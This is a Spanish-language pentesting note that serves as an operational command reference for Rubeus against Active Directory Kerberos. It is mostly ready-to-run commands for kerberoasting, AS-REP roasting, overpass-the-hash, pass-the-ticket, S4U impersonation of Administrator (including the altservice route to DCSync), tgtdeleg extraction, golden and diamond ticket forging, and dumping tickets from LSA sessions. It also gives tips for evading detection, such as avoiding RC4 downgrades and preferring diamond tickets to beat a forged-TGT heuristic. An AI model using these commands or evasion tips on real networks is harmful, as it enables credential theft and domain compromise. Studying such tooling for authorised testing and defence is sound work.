---
tags:
  - Active-Directory
  - Windows
  - Pentesting/Post-Explotacion
Descripción: "Referencia de comandos de Rubeus por familia: roasting, asktgt/asktgs/ptt, s4u (constrained y RBCD), tgtdeleg, forjado y cosecha"
Fecha de actualización: 2026-11-23
Nota previa: "[[00 - Rubeus - qué es y cómo opera]]"
Nota siguiente: "[[02 - El flag _opsec de Rubeus y la huella de las peticiones]]"
Area: "[[Rubeus.base|Rubeus]]"
---

Referencia operativa. El *porqué* de cada técnica está en su nota del área AD; aquí van los comandos que de verdad se teclean. Añade `/nowrap` casi siempre (evita que Rubeus parta el hash/ticket en varias líneas) y `/outfile:` para volcar a fichero.

# Roasting

```powershell
.\Rubeus.exe kerberoast /nowrap /outfile:spn.hash          # todas las cuentas con SPN
.\Rubeus.exe kerberoast /user:svc_sql /nowrap              # dirigido a una cuenta
.\Rubeus.exe kerberoast /rc4opsec                          # evita cuentas AES-only (no fuerza downgrade ruidoso)
.\Rubeus.exe asreproast /nowrap /format:hashcat            # cuentas con DONT_REQ_PREAUTH
```

<mark style="background: #FFB8EBA6;">`/rc4opsec` y `/aes` controlan el etype pedido</mark>: pedir RC4 contra un dominio AES genera el `4769` con `0x17` que delata el roast ([[70 - OPSEC de Kerberos]]).

# Pedir y usar tickets: asktgt / asktgs / ptt

```powershell
.\Rubeus.exe asktgt /user:Administrator /rc4:<hashNT> /nowrap          # overpass-the-hash: hash → TGT
.\Rubeus.exe asktgt /user:Administrator /aes256:<claveAES> /ptt        # preferido: AES, e inyecta el TGT
.\Rubeus.exe asktgs /service:cifs/FILE01 /ticket:<TGT.kirbi> /ptt      # TGT → TGS para un servicio
.\Rubeus.exe ptt /ticket:<ticket.kirbi>                                # inyecta un ticket en la sesión actual
.\Rubeus.exe klist   ;   .\Rubeus.exe purge                            # listar / limpiar la caché
```

<mark style="background: #FF5582A6;">`asktgt /aes256` es el *overpass-the-hash* sigiloso</mark>: convierte una clave AES en un TGT legítimo sin el downgrade a RC4 del PtH clásico.

# Delegación: s4u (constrained y RBCD)

```powershell
# Constrained con protocol transition: suplanta a Administrator contra el SPN permitido
.\Rubeus.exe s4u /user:SQLSVC$ /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/FILE01 /ptt
# El truco del alternate service: reescribe la clase de servicio (cifs→ldap/host) → DCSync en el DC
.\Rubeus.exe s4u /user:WEB01$ /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/DC01 /altservice:ldap,host /ptt
```

Para RBCD, primero controlas una cuenta de máquina con un SPN (o la creas), escribes `msDS-AllowedToActOnBehalfOfOtherIdentity` sobre el objetivo, y luego el mismo `s4u`. Mecánica en [[37 - Delegación basada en recursos (RBCD)]].

# tgtdeleg: un TGT usable sin elevación

```powershell
.\Rubeus.exe tgtdeleg /nowrap      # abusa del truco GSS-API para extraer un TGT reutilizable de la sesión
```

<mark style="background: #8000E1A6;">No necesita admin</mark>: engaña al SSPI para obtener un TGT delegable del usuario actual. Es la pieza del ataque de unconstrained delegation ([[35 - Delegación sin restricciones (unconstrained)]]) y una forma limpia de llevarte un TGT para pivotar.

# Forjado y cosecha

```powershell
.\Rubeus.exe golden /aes256:<krbtgt> /user:Administrator /domain:x.local /sid:<dom-SID> /ptt
.\Rubeus.exe diamond /krbkey:<krbtgt AES> /user:lowpriv /ticketuser:Administrator /ptt    # TGT real → PAC reescrito
.\Rubeus.exe monitor /interval:5 /nowrap     # (admin) cosecha TGTs que llegan — delegación unconstrained
.\Rubeus.exe dump /nowrap                    # (admin) vuelca tickets de todas las sesiones LSA
```

> [!warning]+ Golden/diamond piden la clave de krbtgt
> `golden` y `diamond` necesitan la clave de `krbtgt` (vía DCSync, [[33 - DCSync]]). Prefiere **`diamond`** a `golden`: parte de un TGT legítimo (hay `AS-REQ` real) y evade la heurística "TGT sin AS-REQ" — comparativa en [[71 - Forjado de tickets y su detección]].

> [!info]+ Fuentes
> [Rubeus — command reference (SpecterOps)](https://docs.specterops.io/ghostpack-docs/Rubeus-mdx), [GhostPack/Rubeus README](https://github.com/GhostPack/Rubeus). Qué es y cómo se lanza, en [[00 - Rubeus - qué es y cómo opera]].
